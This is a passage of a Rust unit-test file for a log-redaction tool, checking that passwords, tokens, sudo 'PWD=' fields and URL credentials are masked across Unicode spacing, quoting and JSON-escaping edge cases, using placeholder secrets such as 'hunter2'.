fn an_escaped_key_quote_before_a_line_break_counts_quotes_on_one_line() {
    let out = masked("msg=\\\"PWD:\n\\\" PWD=/a");
    assert!(!out.contains("/a"), "{out}");
}

/// A `PWD` in any layout is masked, each a way a password once survived a
/// rule that read sudo's working directory from free text, and no input
/// panics, multi-byte white space among them.
#[test]
fn pwd_in_any_layout_is_a_password() {
    let leaks: Vec<&str> = [
        "sudo:    alice : (command continued) connect ; PWD=/secret ; USER=sa",
        "<85>1 - sudo: connection : failed - ; PWD=/secret ; USER=sa",
        "sudo: connection : PWD=/secret;SERVER=db ; USER=sa ; DATABASE=payroll",
        "TTY=db ; PWD=/secret ; USER=sa",
        "Dec  2 02:37:40 : alice : TTY=pts/0 ; PWD=/secret ; USER=root ; COMMAND=/bin/ls",
        "sudo: alice : TTY=pts/0 ; CHROOT=/srv/jail ; PWD=/secret ; USER=root",
        "<85>Dec  2 02:37:40 mail.example.com sudo:    alice : PWD=/secret ; USER=root ; COMMAND=/usr/bin/true",
        "<85>1 2026-12-02T02:37:40.174594+00:00 mail.example.com sudo - - -     alice : PWD=/secret ; USER=root ; COMMAND=/usr/bin/true",
        "Dec  2 02:37:40 ci sudo[812]: jenkins : a password is required ; PWD=/secret ; USER=root ; COMMAND=/bin/ls",
        "sudo: alice : HOST=web-01 ; PWD=/secret ; USER=root ; COMMAND=/bin/ls",
        "sudo 812 - alice : PWD=secret ; USER=root ; COMMAND=/bin/ls",
        " sudo: alice : PWD=secret ; USER=root ; COMMAND=/bin/ls",
        " sudo - - alice : PWD=secret ; USER=root ; COMMAND=/bin/ls",
        "hello\u{a0}world : PWD=secret",
        "sudo:\u{a0}alice : TTY=pts/0 ; PWD=secret ; USER=root ; COMMAND=/bin/ls",
        "sudo:\u{3000}alice : TTY=pts/0 ; PWD=secret ; USER=root",
        "\u{3000}TTY=x ; PWD=/secret ; USER=root",
        "TTY=\u{a0} ; PWD=secret\u{3000} ; USER=\u{202f}root",
        "{\"a\":\"x sudo: alice : failed\",\"b\":\" ; PWD=secret ; USER=root ; COMMAND=/bin/ls\"}",
        "{\"a\":\"x sudo: alice : TTY=1\",\"b\":\" ; PWD=secret\",\"c\":\" ; USER=root\",\"d\":\" ; COMMAND=/bin/ls\"}",
        "{\"msg\":\"x sudo: alice : line1\\n ; PWD=secret\\n ; USER=root ; COMMAND=/bin/ls\"}",
        "{\"a\":\"x TTY=1\",\"b\":\" ; PWD=/secret ; USER=root\"}",
        "{\"a\":\"x TTY=1 ; PWD=/secret\",\"c\":\" ; USER=root\"}",
        "{\"msg\":\"TTY=1 ; PWD=/secret ; USER=root\\\"\"}",
        "msg=\" TTY=x ; PWD=/secret ; USER=r\"",
        "msg=\"TTY=x ; PWD=/secret ; USER=r\"",
        "TTY=x ; PWD=/secret\n ; USER=root",
        "TTY=x\n ; PWD=/secret ; USER=root",
        "sudo: alice : \"PWD\"=secret ; USER=root ; COMMAND=/bin/ls",
        "sudo: alice : PWD = secret ; USER=root ; COMMAND=/bin/ls",
        "sudo: alice : PWD=>secret ; USER=root ; COMMAND=/bin/ls",
        "sudo: alice : PWD%3Dsecret ; USER=root ; COMMAND=/bin/ls",
        "sudo: alice : PWD=\"secret\" ; USER=root ; COMMAND=/bin/ls",
        "alice : TTY=x ; \"PWD\"=/secret ; USER=root",
        "alice : TTY=x ; PWD = /secret ; USER=root",
        "alice : TTY=x ; PWD=>/secret ; USER=root",
        "alice : TTY=x ; PWD%3D/secret ; USER=root",
        "alice : TTY=x ; PWD\u{ff1d}/secret ; USER=root",
        "alice : TTY=x ; PWD=\"/secret\" ; USER=root",
        "alice : TTY=x ; PWD='/secret' ; USER=root",
        "alice : TTY=x ; PWD=/secret\\x ; USER=root",
        "alice : TTY=x ; PWD=/secret ; USER=ro'ot",
    ]
    .into_iter()
    .filter(|line| masked(line).contains("secret"))
    .collect();
    assert!(leaks.is_empty(), "{leaks:#?}");
}

/// A password in a look-alike of sudo's line, a lower-case `pwd` or a PWD not
/// set off by sudo's separators masks to the same text with its value covered.
#[test]
fn pwd_in_a_sudo_look_alike_masks_its_value() {
    for (line, want) in [
        (
            "TTY=pts/0 ; PWD=hunter2 ; COMMAND=/bin/ls",
            "TTY=pts/0 ; PWD=[REDACTED] ; COMMAND=/bin/ls",
        ),
        // A named field before PWD reads as sudo's only in sudo's syslog line.
        (
            "HOST=db ; PWD=secret ; USER=sa",
            "HOST=db ; PWD=[REDACTED] ; USER=sa",
        ),
        (
            "TTY=x ; PWD=secret ; USER=sa",
            "TTY=x ; PWD=[REDACTED] ; USER=sa",
        ),
        (
            "CHROOT=/ ; PWD=secret ; USER=sa ; COMMAND=/bin/x",
            "CHROOT=/ ; PWD=[REDACTED] ; USER=sa ; COMMAND=/bin/x",
        ),
        (
            "alice : TTY=pts/0 ; PWD=secret ; USER=root ; COMMAND=/bin/ls",
            "alice : TTY=pts/0 ; PWD=[REDACTED] ; USER=root ; COMMAND=/bin/ls",
        ),
        (
            "sudo: alice : TTY=pts/0 ; PWD=secret ; USER=root",
            "sudo: alice : TTY=pts/0 ; PWD=[REDACTED] ; USER=root",
        ),
        (
            "sudo[1]: alice : HOST=h ; CHROOT=/j ; PWD=secret ; USER=root",
            "sudo[1]: alice : HOST=h ; CHROOT=/j ; PWD=[REDACTED] ; USER=root",
        ),
        (
            "sudo: alice : TTY=x ; failed ; PWD=secret ; USER=root ; COMMAND=/bin/ls",
            "sudo: alice : TTY=x ; failed ; PWD=[REDACTED] ; USER=root ; COMMAND=/bin/ls",
        ),
        (
            "sudo: alice : Uid=sa ; TTY=x ; PWD=secret ; USER=root ; COMMAND=/bin/ls",
            "sudo: alice : Uid=sa ; TTY=x ; PWD=[REDACTED] ; USER=root ; COMMAND=/bin/ls",
        ),
        (
            "user : TTY=pts/0 ; pwd=hunter2 ; USER=root",
            "user : TTY=pts/0 ; pwd=[REDACTED] ; USER=root",
        ),
        (
            "TTY=pts/0;PWD=hunter2;USER=root",
            "TTY=pts/0;PWD=[REDACTED];USER=root",
        ),
        ("PWD=hunter2 ; USER=root", "PWD=[REDACTED] ; USER=root"),
        (
            "Uid=sa ; PWD=hunter2 ; USER=root",
            "Uid=sa ; PWD=[REDACTED] ; USER=root",
        ),
        (
            " : PWD=hunter2 ; USER=root",
            " : PWD=[REDACTED] ; USER=root",
        ),
        (
            "alice : PWD=hunter2 ; COMMAND=/bin/ls",
            "alice : PWD=[REDACTED] ; COMMAND=/bin/ls",
        ),
        (
            "alice : pwd=hunter2 ; USER=root",
            "alice : pwd=[REDACTED] ; USER=root",
        ),
        (
            "alice :\nUid=sa ; PWD=hunter2 ; USER=root",
            "alice :\nUid=sa ; PWD=[REDACTED] ; USER=root",
        ),
        (
            "Server=db;Uid=sa : x;PWD=hunter2 ; USER=root",
            "Server=db;Uid=sa : x;PWD=[REDACTED] ; USER=root",
        ),
        (
            "conn : Server=db ; PWD=hunter2 ; USER=sa",
            "conn : Server=db ; PWD=[REDACTED] ; USER=sa",
        ),
        // Without sudo's tag, a user name and COMMAND, a PWD opening the entry is a password.
        (
            "connection : PWD=secret ; USER=alice",
            "connection : PWD=[REDACTED] ; USER=alice",
        ),
        (
            "Server=db : PWD=hunter2 ; USER=root",
            "Server=db : PWD=[REDACTED] ; USER=root",
        ),
        (
            "Uid=sa : PWD=hunter2 ; USER=root",
            "Uid=sa : PWD=[REDACTED] ; USER=root",
        ),
        (
            "conn : failed ; PWD=hunter2 ; USER=sa",
            "conn : failed ; PWD=[REDACTED] ; USER=sa",
        ),
        (
            "connection : PWD=hunter2 ; USER=alice ; COMMAND=/bin/ls",
            "connection : PWD=[REDACTED] ; USER=alice ; COMMAND=/bin/ls",
        ),
        (
            "sudo: alice : PWD=hunter2 ; USER=root",
            "sudo: alice : PWD=[REDACTED] ; USER=root",
        ),
        (
            "sudo: alice : PWD=hunter2 ; USER=root ; TTY=x ; COMMAND=/bin/ls",
            "sudo: alice : PWD=[REDACTED] ; USER=root ; TTY=x ; COMMAND=/bin/ls",
        ),
        (
            "pseudo: alice : PWD=hunter2 ; USER=root ; COMMAND=/bin/ls",
            "pseudo: alice : PWD=[REDACTED] ; USER=root ; COMMAND=/bin/ls",
        ),
        (
            "sudo: Uid=sa : PWD=hunter2 ; USER=root ; COMMAND=/bin/ls",
            "sudo: Uid=sa : PWD=[REDACTED] ; USER=root ; COMMAND=/bin/ls",
        ),
        (
            "sudo:alice : PWD=hunter2 ; USER=root ; COMMAND=/bin/ls",
            "sudo:alice : PWD=[REDACTED] ; USER=root ; COMMAND=/bin/ls",
        ),
        (
            "sudo[]: alice : PWD=hunter2 ; USER=root ; COMMAND=/bin/ls",
            "sudo[]: alice : PWD=[REDACTED] ; USER=root ; COMMAND=/bin/ls",
        ),
        (
            "sudo: conn : failed=1 ; PWD=hunter2 ; USER=sa ; COMMAND=/bin/ls",
            "sudo: conn : failed=1 ; PWD=[REDACTED] ; USER=sa ; COMMAND=/bin/ls",
        ),
    ] {
        assert_eq!(masked(line), want, "{line}");
    }
}

/// The line of the big list of naughty strings holding `marker`.
fn naughty(marker: &str) -> String {
    let bytes = crate::sub::scrub::shared_tests::corpus::file_bytes("naughty-strings", "blns.txt");
    crate::sub::scrub::shared_tests::corpus::lines(&bytes)
        .map(|(_, line)| String::from_utf8_lossy(line).into_owned())
        .find(|line| line.contains(marker))
        .unwrap_or_else(|| panic!("no naughty string holds {marker:?}"))
}

/// A term of letters with no ASCII in it names a credential, in a structured
/// field's name and in a key in free text, upper case and lower alike.
#[test]
fn non_ascii_credential_names_read_the_same_in_fields_and_in_text() {
    let matcher = CredentialMatcher::new([
        "\u{5bc6}\u{78bc}",
        "p\u{e4}ssword",
        "\u{43f}\u{430}\u{440}\u{43e}\u{43b}\u{44c}",
    ])
    .unwrap();
    assert!(!matcher.is_empty());
    let named = [
        "\u{5bc6}\u{78bc}",
        "db_\u{5bc6}\u{78bc}",
        "x-\u{5bc6}\u{78bc}",
        "P\u{c4}SSWORD",
        "db_p\u{e4}ssword",
        "dbP\u{e4}ssword",
        "\u{41f}\u{410}\u{420}\u{41e}\u{41b}\u{42c}",
        "user.\u{43f}\u{430}\u{440}\u{43e}\u{43b}\u{44c}",
    ];
    for name in named {
        assert!(matcher.matches(name, ""), "field {name}");
        let text = format!("{name}=hunter2 next");
        let out = mask_text(&text, &matcher, MASK);
        assert_eq!(out, format!("{name}={MASK} next"), "text {name}");
        let text = format!("{name}: hunter2, next");
        let colon = mask_text(&text, &matcher, MASK);
        assert_eq!(colon, format!("{name}: {MASK}, next"), "colon {name}");
    }
    for name in [
        "status",
        "\u{43f}\u{430}\u{440}\u{43e}\u{43b}\u{44c}_s\u{f6}rt",
        "\u{5bc6}",
        "\u{78bc}\u{5bc6}",
    ] {
        assert!(!matcher.matches(name, ""), "field {name}");
        let text = format!("{name}=hunter2 next");
        assert_eq!(mask_text(&text, &matcher, MASK), text, "text {name}");
    }
    // The default terms read a name with a non-ASCII letter in it as before.
    assert!(is_credential_name("\u{e9}Password", ""));
    assert!(is_credential_name("db_PASSWORD", ""));
    assert!(!is_credential_name("caf\u{e9}", ""));
    // Names products give credentials whole, in any case and with `-` or `_`.
    for name in [
        "SecretString",
        "dbpass",
        "DBPASS",
        "rootpass",
        "adminpwd",
        "userpw",
        "authtoken",
        "x-csrftoken",
        "X_CSRFTOKEN",
        "PHPSESSID",
        "laravel_session",
        "SECRET_KEY_BASE",
        "x-functions-key",
        "x_functions_key",
        "otp",
        "recovery_code",
    ] {
        assert!(is_credential_name(name, ""), "{name}");
        let text = format!("{name}=hunter2xyz next");
        assert_eq!(masked(&text), format!("{name}={MASK} next"), "{name}");
    }
    for name in ["otp_enabled", "session", "functions", "string"] {
        assert!(!is_credential_name(name, ""), "{name}");
    }
    // No shorter name abbreviates one, as a switch does a parameter.
    for name in WHOLE {
        assert!(SENSITIVE_FIELDS.contains(&name), "{name}");
    }
    let matcher = CredentialMatcher::default_terms();
    for name in ["user", "root", "admin", "recovery", "laravel"] {
        assert_eq!(matcher.parameter_term(name), None, "{name}");
    }
    assert!(matcher.parameter_term("Passw").is_some());
}

/// Every space the masking rules read, in the naughty strings' own list and
/// the ones they leave out, bar the two line ends.
fn blanks() -> Vec<char> {
    let list = naughty("\u{202f}\u{205f}\u{3000}");
    let mut blanks: Vec<char> = list.chars().filter(|c| c.is_whitespace()).collect();
    blanks.extend([
        ' ', '\t', '\u{b}', '\u{c}', '\u{85}', '\u{a0}', '\u{1680}', '\u{2000}', '\u{2007}',
        '\u{2009}', '\u{200a}', '\u{2028}', '\u{2029}', '\u{202f}', '\u{205f}', '\u{3000}',
        '\u{1c}', '\u{1f}',
    ]);
    blanks.sort_unstable();
    blanks.dedup();
    assert!(blanks.len() >= 15, "{blanks:?}");
    blanks
}

/// Unicode blanks set a key off from its value as spaces do, after `=` and
/// before it, and the secret is gone from what comes out, not only masked.
#[test]
fn unicode_blanks_around_an_equals_sign_hold_the_key_and_value_together() {
    for blank in blanks() {
        for (text, want) in [
            (
                format!("password{blank}={blank}hunter2secret next"),
                format!("password{blank}={blank}{MASK} next"),
            ),
            (
                format!("password={blank}hunter2secret"),
                format!("password={blank}{MASK}"),
            ),
            (
                format!("password{blank}=hunter2secret"),
                format!("password{blank}={MASK}"),
            ),
            (
                format!("password{blank}:{blank}hunter2secret, next"),
                format!("password{blank}:{blank}{MASK}, next"),
            ),
        ] {
            let out = masked(&text);
            assert!(!out.contains("hunter2secret"), "{blank:?}: {out:?}");
            assert_eq!(out, want, "{blank:?}");
        }
    }
    // A line end still ends the pair.
    assert_eq!(masked("password=\nhunter2"), "password=[REDACTED]\nhunter2");
    assert_eq!(
        masked("password=\r\nhunter2"),
        "password=[REDACTED]\r\nhunter2"
    );
}

/// Characters that print nothing around a separator don't hide the value.
#[test]
fn zero_width_characters_around_a_separator_hold_the_key_and_value_together() {
    for ignorable in [
        '\u{200b}', '\u{200c}', '\u{200d}', '\u{2060}', '\u{feff}', '\u{ad}', '\u{200e}',
        '\u{fe0f}',
    ] {
        for text in [
            format!("password{ignorable}=hunter2secret next"),
            format!("password={ignorable}hunter2secret next"),
            format!("password{ignorable} = {ignorable}hunter2secret next"),
            format!("password{ignorable}: hunter2secret next"),
            format!("{{\"password\"{ignorable}: \"hunter2secret\"}}"),
        ] {
            let out = masked(&text);
            assert!(!out.contains("hunter2secret"), "{ignorable:?}: {out:?}");
            assert!(out.contains(MASK), "{ignorable:?}: {out:?}");
        }
    }
}

/// An unquoted value ends at the first space whatever its script, as at an
/// ASCII one, and groups of digits run on across any of them: the text with
/// any blank in it masks as the same text with spaces does.
#[test]
fn an_unquoted_value_ends_at_the_same_places_for_every_space() {
    for blank in blanks() {
        for text in [
            "password=hunter 2tail x",
            "password=hunter tail x",
            "password=hunter 2 3 4 tail x",
            "password: hunter 2tail, x",
            "password: a b, c",
            "pin=1234 5678 x",
            "Authorization: Basic abc x",
            "Authorization: Digest username=\"u\", response=\"r\" x",
        ] {
            let spaced = text.replace(' ', &blank.to_string());
            let want = masked(text).replace(' ', &blank.to_string());
            assert_eq!(masked(&spaced), want, "{blank:?}: {spaced:?}");
        }
        let split = format!("password=hunter{blank}2tail");
        assert!(!masked(&split).contains("2tail"), "{blank:?}");
    }
}

#[test]
fn an_authorization_scheme_and_its_credentials_are_one_value_across_unicode_blanks() {
    for blank in ['\u{a0}', '\u{202f}', '\u{3000}', '\u{2009}', ' '] {
        let text = format!("Authorization: Basic{blank}dXNlcjpwYXNz next");
        assert_eq!(
            masked(&text),
            format!("Authorization: {MASK} next"),
            "{blank:?}"
        );
        let equals =
            format!("authorization=Digest{blank}username=\"u\",{blank}response=\"r\" next");
        assert_eq!(
            masked(&equals),
            format!("authorization={MASK} next"),
            "{blank:?}"
        );
    }
}

/// Grouped digits run on across a blank and a digit of any script.
#[test]
fn grouped_digits_of_any_script_are_one_value() {
    // The naughty strings' own full-width and Arabic-Indic runs.
    let wide = naughty("\u{ff11}\u{ff12}\u{ff13}");
    let arabic = naughty("\u{661}\u{662}\u{663}");
    for digits in [
        "1234\u{202f}5678\u{202f}9012".to_owned(),
        "1234\u{a0}5678".to_owned(),
        format!("{wide} {wide} {wide}"),
        format!("{arabic} {arabic}"),
        "+61\u{202f}412\u{202f}345\u{202f}678".to_owned(),
    ] {
        assert_eq!(
            masked(&format!("password={digits}")),
            format!("password={MASK}"),
            "{digits}"
        );
        assert_eq!(
            masked(&format!("password: {digits}, tail")),
            format!("password: {MASK}, tail"),
            "{digits}"
        );
    }
}

/// A multi-word value in typographic quotes is masked whole, as in ASCII ones.
#[test]
fn a_value_in_typographic_quotes_is_masked_whole() {
    // From the naughty strings: `<foo val=\u{201c}bar\u{201d} />`.
    let line = naughty("val=\u{201c}bar\u{201d}");
    let val = CredentialMatcher::new(["val"]).unwrap();
    assert_eq!(mask_text(&line, &val, MASK), format!("<foo val={MASK} />"));
    for (text, want) in [
        (
            "password=\u{201c}hunter two three\u{201d} next",
            "password=[REDACTED] next",
        ),
        (
            "password=\u{2018}hunter two\u{2019} next",
            "password=[REDACTED] next",
        ),
        (
            "password=\u{201e}hunter two\u{201c} next",
            "password=[REDACTED] next",
        ),
        (
            "password=\u{ab}hunter two\u{bb} next",
            "password=[REDACTED] next",
        ),
        (
            "password: \u{201c}hunter two\u{201d}, next",
            "password: [REDACTED], next",
        ),
        (
            "\u{201c}password\u{201d}: \u{201c}hunter two\u{201d} next",
            "\u{201c}password\u{201d}: [REDACTED] next",
        ),
        ("password=\u{201c}hunter two", "password=[REDACTED]"),
    ] {
        assert_eq!(masked(text), want, "{text}");
    }
    // A quote that closes on another line doesn't take the next line.
    assert_eq!(
        masked("password=\u{201c}hunter\nnext\u{201d}"),
        "password=[REDACTED]\nnext\u{201d}"
    );
}

/// A custom mask is escaped where it sits inside JSON quotes, so the record
/// stays valid JSON and holds the mask as written.
#[test]
fn a_custom_mask_is_escaped_inside_json_quotes() {
    let matcher = CredentialMatcher::new(SENSITIVE_FIELDS).unwrap();
    for mask in [
        "a\"b",
        "back\\slash",
        "two\nlines",
        "tab\t\u{1}",
        "caf\u{e9}\"\\",
        "[R]",
    ] {
        let text = r#"{"user":"alice","password":"hunter2","note":"x"}"#;
        let out = mask_text(text, &matcher, mask);
        let value: Value =
            serde_json::from_str(&out).unwrap_or_else(|e| panic!("{mask:?}: {e}: {out}"));
        assert_eq!(value["password"], mask, "{mask:?}");
        assert_eq!(value["user"], "alice");
        assert_eq!(value["note"], "x");
        // Masks after the first one land where the run lengths say.
        let two = r#"{"password":"a","token":"b","k":"v"}"#;
        let out = mask_text(two, &matcher, mask);
        let value: Value =
            serde_json::from_str(&out).unwrap_or_else(|e| panic!("{mask:?}: {e}: {out}"));
        assert_eq!(
            (&value["password"], &value["token"], &value["k"]),
            (&Value::from(mask), &Value::from(mask), &Value::from("v"))
        );
        // A JSON number takes the quoted mask and a JSON null stays.
        let scalars = r#"{"password":-12.5e3,"token":null,"k":"v"}"#;
        let out = mask_text(scalars, &matcher, mask);
        let value: Value =
            serde_json::from_str(&out).unwrap_or_else(|e| panic!("{mask:?}: {e}: {out}"));
        assert_eq!(
            (&value["password"], &value["token"]),
            (&Value::from(mask), &Value::Null)
        );
        assert_eq!(mask_text(&out, &matcher, mask), out, "{mask:?}");
        // Each pass's value inside a string, and inside a string held in one.
        for msg in [
            "x password=hunter2 user=bob",
            "run --password hunter2 now",
            "GET https://bob:hunter2@example.com/",
            "sent bearer hunter2xyz",
            "GET /x?sig=hunter2&y=1",
            "GET /x?sig=hunter2",
            "sent bearer hunter2xyz to x",
            "X-Upstream: Basic hunter2Qv7x",
            "illegal header value b'Bearer hunter2'",
        ]
        .map(String::from)
        .into_iter()
        // A quote inside a value is part of it, and a value that only starts
        // with the mask is still a secret.
        .chain([
            "sent bearer abc\"hunter2".to_owned(),
            "GET /x?sig=abc\"hunter2&y=1".to_owned(),
            format!("sent bearer {mask}hunter2"),
            format!("sent bearer {mask},hunter2"),
            format!("sent bearer {mask}\"hunter2"),
            format!("run --password {mask},hunter2 now"),
            format!("run --password {mask}\"hunter2 now"),
            format!("run --password \"{mask}\"hunter2 now"),
            format!("run --password '{mask}'hunter2 now"),
            "run --password \"abc\"hunter2 now".to_owned(),
            // Pieces a shell joins into one argument: hand rows, as no
            // corpus record holds one.
            "run --password \"abc\"\"hunter2\" now".to_owned(),
            "run --password \"abc\"+hunter2 now".to_owned(),
            "run --password abc\"hunter2\" now".to_owned(),
            "run --password 'abc'hunter2 now".to_owned(),
            "run --password abc\"x hunter2\" now".to_owned(),
            format!("run --password \"{mask}\"\"hunter2\" now"),
            format!("GET /x?sig={mask},hunter2&y=1"),
        ]) {
            masked_in_json_strings(&matcher, mask, &msg);
        }
        // A lone quote before the value reads as opening a string inside the
        // JSON string, so the mask may be written escaped for one, and the
        // string's close stays in place.
        let escaped = serde_json::to_string(mask).unwrap();
        let forms = [mask, &escaped[1..escaped.len() - 1]];
        masked_in_json_strings_as(&matcher, mask, &forms, "say \"hi bearer hunter2xyz");
    }
    // A mask holding a space is one value, escaped or not, and outside any
    // string a quoted mask that only starts the value is no mask.
    for mask in ["[REDACTED SECRET]", "q\" r\\", "\"a\" b"] {
        masked_in_json_strings(&matcher, mask, "run --password hunter2 now");
    }
    for mask in ["[R]", "[REDACTED SECRET]"] {
        for text in [
            "run --password hunter2 now".to_owned(),
            format!("run --password \"{mask}\"hunter2 now"),
            format!("run --password '{mask}'hunter2 now"),
            format!("run --password \"{mask}\"\"hunter2\" now"),
            "run --password \"abc\"\"hunter2\" now".to_owned(),
            "run --password abc\"hunter2\" now".to_owned(),
            "run --password \"abc\"'hunter2' now".to_owned(),
            "run --password abc'x hunter2' now".to_owned(),
            "run --password abc\"x hunter2\" now".to_owned(),
            "run --password don'thunter2 now".to_owned(),
            // A string holding the flag closes the value.
            "'run --password hunter2' now".to_owned(),
            format!("'run --password {mask}' and 'run --password hunter2'"),
            // A shell's escaped quote outside any string: hand rows, as no
            // corpus record holds one.
            "run --password abc\\\"hunter2 now".to_owned(),
            "run --password abc\\\"x\\\"hunter2 now".to_owned(),
            format!("run --password {mask}\\\"hunter2 now"),
            format!("run --password {mask}\"hunter2\" now"),
            format!("run --password {mask}hunter2 now"),
        ] {
            let out = mask_text(&text, &matcher, mask);
            assert!(
                out.contains(mask) && !out.contains("hunter2"),
                "{mask:?}: {out}"
            );
            assert_eq!(mask_text(&out, &matcher, mask), out, "{mask:?}");
        }
        // Escaped JSON outside any string: its `\"` close, then a blank or
        // punctuation, still ends the value. Hand rows, as no corpus record
        // holds escaped JSON outside a string.
        for (text, want) in [
            (
                "{\\\"cmd\\\":\\\"run --password hunter2\\\"}",
                format!("{{\\\"cmd\\\":\\\"run --password {mask}\\\"}}"),
            ),
            (
                "{\\\"cmd\\\":\\\"run --password hunter2\\\",\\\"n\\\":1}",
                format!("{{\\\"cmd\\\":\\\"run --password {mask}\\\",\\\"n\\\":1}}"),
            ),
            (
                "cmd=\\\"run --password hunter2\\\" n=1",
                format!("cmd=\\\"run --password {mask}\\\" n=1"),
            ),
            (
                "[\\\"run --password hunter2\\\"]",
                format!("[\\\"run --password {mask}\\\"]"),
            ),
            (
                "[\\\"bearer hunter2xyz\\\"]",
                format!("[\\\"bearer {mask}\\\"]"),
            ),
            (
                "f(\\\"bearer hunter2xyz\\\"); status=ok",
                format!("f(\\\"bearer {mask}\\\"); status=ok"),
            ),
        ] {
            assert_eq!(mask_text(text, &matcher, mask), want, "{mask:?}");
        }
    }
}

/// `msg` masked as a JSON string's value and as one inside a JSON string held
/// in another: valid JSON, holding `mask` and no `hunter2`, and a second pass
/// changes nothing.
fn masked_in_json_strings(matcher: &CredentialMatcher, mask: &str, msg: &str) {
    masked_in_json_strings_as(matcher, mask, &[mask], msg);
}

/// As [`masked_in_json_strings`], with the decoded value holding one of
/// `forms` of the mask.
fn masked_in_json_strings_as(matcher: &CredentialMatcher, mask: &str, forms: &[&str], msg: &str) {
    let inner = serde_json::json!({ "msg": msg }).to_string();
    for text in [inner.clone(), serde_json::json!({ "m": inner }).to_string()] {
        let out = mask_text(&text, matcher, mask);
        let mut value: Value =
            serde_json::from_str(&out).unwrap_or_else(|e| panic!("{mask:?}: {e}: {out}"));
        if let Some(held) = value["m"].as_str() {
            value = serde_json::from_str(held).unwrap_or_else(|e| panic!("{mask:?}: {e}: {out}"));
        }
        let got = value["msg"].as_str().unwrap();
        assert!(
            forms.iter().any(|f| got.contains(f)) && !got.contains("hunter2"),
            "{mask:?}: {got}"
        );
        assert_eq!(mask_text(&out, matcher, mask), out, "{mask:?}");
    }
}

/// With a mask holding a quote, a backslash and a control character, every
/// real JSON record that parses still parses once masked, through `serde_json`
/// and sonic-rs, and a second pass changes nothing.
#[test]
fn a_custom_mask_keeps_real_json_records_json() {
    use crate::sub::scrub::shared_tests::corpus::for_each_record_of;
    let matcher = CredentialMatcher::default_terms();
    let mask = "q\"b\\c\u{1}";
    let parses = |text: &str| {
        #[cfg(any(target_arch = "x86_64", target_arch = "aarch64"))]
        let sonic = sonic_rs::from_str::<Value>(text).is_ok();
        #[cfg(not(any(target_arch = "x86_64", target_arch = "aarch64")))]
        let sonic = true;
        sonic && serde_json::from_str::<Value>(text).is_ok()
    };
    let (mut records, mut masked) = (0_usize, 0_usize);
    let mut broken: Vec<String> = Vec::new();
    for_each_record_of(&["json", "ndjson"], |r| {
        let Ok(text) = std::str::from_utf8(r.bytes) else {
            return;
        };
        if !parses(text) {
            return;
        }
        records += 1;
        let out = mask_text(text, matcher, mask);
        if out == text {
            return;
        }
        masked += 1;
        if !parses(&out) || mask_text(&out, matcher, mask) != out {
            broken.push(r.at());
        }
    });
    println!("{records} JSON records, {masked} masked");
    assert!(masked > 10, "{masked} of {records} masked");
    assert!(broken.is_empty(), "{broken:#?}");
}

/// A custom mask is escaped where it sits inside single quotes, and each
/// cover's length is the bytes it writes, so later spans land in place.
#[test]
fn a_custom_mask_is_escaped_inside_single_quotes() {
    let matcher = CredentialMatcher::new(SENSITIVE_FIELDS).unwrap();
    for (mask, inside) in [
        ("it's", "it\\'s"),
        ("back\\slash", "back\\\\slash"),
        ("two\nlines\r", "two\\nlines\\r"),
        ("[R]", "[R]"),
    ] {
        let text = "password='hunter2' token='b' note='x'";
        let want = format!("password='{inside}' token='{inside}' note='x'");
        let out = mask_text(text, &matcher, mask);
        assert_eq!(out, want, "{mask:?}");
        assert_eq!(mask_text(&want, &matcher, mask), want, "{mask:?}");
        for cover in [
            Cover::Mask,
            Cover::JsonMask,
            Cover::TwiceJsonMask,
            Cover::QuotedMask,
            Cover::SingleQuotedMask,
        ] {
            let spans = vec![Span {
                start: 2,
                end: 3,
                cover,
            }];
            let token = Mask::plain(mask);
            let (mut n, mut open) = (Written::default(), Open::default());
            let out = pass(
                "x=v y".into(),
                (token, CredentialMatcher::default_terms()),
                &mut n,
                &mut open,
                |out| {
                    mask_spans(out, spans);
                },
            );
            assert_eq!(out.len(), 4 + cover.len(token), "{cover:?} {mask:?}");
        }
    }
}

/// A name in another script that means something else isn't a credential, and
/// neither is an ASCII name that merely contains one.
#[test]
fn a_non_latin_name_meaning_something_else_is_not_masked() {
    for name in [
        "\u{43a}\u{43b}\u{44e}\u{447}",
        "\u{440}\u{430}\u{441}\u{441}\u{43e}\u{43b}",
        "\u{43f}\u{430}\u{440}\u{43e}\u{43b}\u{44c}",
        "\u{3c8}\u{3bf}\u{3c1}\u{3bf}\u{3c2}",
        "\u{540d}\u{524d}",
        "\u{627}\u{633}\u{645}",
        "caf\u{e9}",
        "passe\u{301}",
        "\u{43d}\u{430}\u{437}\u{432}\u{430}\u{43d}\u{438}\u{435}",
    ] {
        assert!(!is_credential_name(name, ""), "field {name:?}");
        let text = format!("{name}=value next {name}: other, end");
        assert_eq!(masked(&text), text, "{name:?}");
    }
}

#[test]
fn coarse_cases_match_the_corpus() {
    let corpus = corpus();
    for case in cases(&corpus, "coarse_cases") {
        let input = fill(text_field(case, "input"), MASK);
        let should_mask = case["should_mask"].as_bool().expect("should_mask");
        assert_eq!(masked(&input) != input, should_mask, "case {}", case["id"]);
    }
}

/// Where each URL's `://`, the `:` ending its user and the `@` ending its password sit, in chars, reading the grammar one step at a time, as a check on the scanner.
///
/// A URL starts at `://`. The user holds no white space, `:`, `/` or `@` and ends
/// at a `:`. The password runs to the last `@` a host follows, never past white
/// space or the next `://`. The next URL is looked for from that `@`.
fn reference_userinfo(chars: &[char]) -> Vec<(usize, usize, usize)> {
    let starts_head = |i: usize| chars.get(i..i + 3) == Some(&[':', '/', '/'][..]);
    let host_follows = |at: usize| {
        let mut end = at + 1;
        while end < chars.len() && !chars[end].is_whitespace() && !"@/?#".contains(chars[end]) {
            end += 1;
        }
        end == chars.len() || chars[end].is_whitespace() || "/?#".contains(chars[end])
    };
    let find_head = |from: usize| (from..chars.len()).find(|&i| starts_head(i));
    let mut found = Vec::new();
    let mut head = find_head(0);
    while let Some(h) = head {
        let mut colon = h + 3;
        while colon < chars.len() && !chars[colon].is_whitespace() && !":/@".contains(chars[colon])
        {
            colon += 1;
        }
        if colon < chars.len() && chars[colon] == ':' {
            let mut run_end = colon + 1;
            while run_end < chars.len() && !chars[run_end].is_whitespace() && !starts_head(run_end)
            {
                run_end += 1;
            }
            let ats: Vec<usize> = (colon + 1..run_end)
                .filter(|&i| chars[i] == '@' && host_follows(i))
                .collect();
            if let Some(&at) = ats.last() {
                found.push((h, colon, at));
                head = find_head(at);
                continue;
            }
        }
        head = find_head(h + 1);
    }
    found
}

/// Masks URL userinfo where [`reference_userinfo`] finds it.
fn reference_mask(text: &str, mask: &str, keep_user: bool) -> String {
    let chars: Vec<char> = text.chars().collect();
    let mut out = String::new();
    let mut copied = 0;
